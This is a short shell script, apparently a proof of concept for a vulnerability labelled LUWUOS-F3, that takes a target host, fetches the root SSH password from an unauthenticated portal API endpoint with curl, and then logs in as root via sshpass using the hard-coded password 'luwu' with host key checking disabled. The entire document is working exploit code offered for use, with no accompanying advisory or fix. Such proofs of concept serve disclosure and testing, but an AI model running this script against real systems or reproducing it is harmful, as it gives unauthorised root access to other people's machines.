#!/bin/sh
# LUWUOS-F3 - hard-coded root credentials: obtain the password from the unauthenticated
# portal API, then log in over SSH as root.
# Requires: curl, sshpass (or type the password manually).
# Usage: ./poc.sh <host>
set -e
HOST="${1:?usage: ./poc.sh <host>}"

echo "[1] unauthenticated credential disclosure"
curl -s "http://${HOST}/portal-api/system/ssh"
echo

echo "[2] root SSH login with the disclosed password"
sshpass -p luwu ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  "root@${HOST}" 'id; hostname'
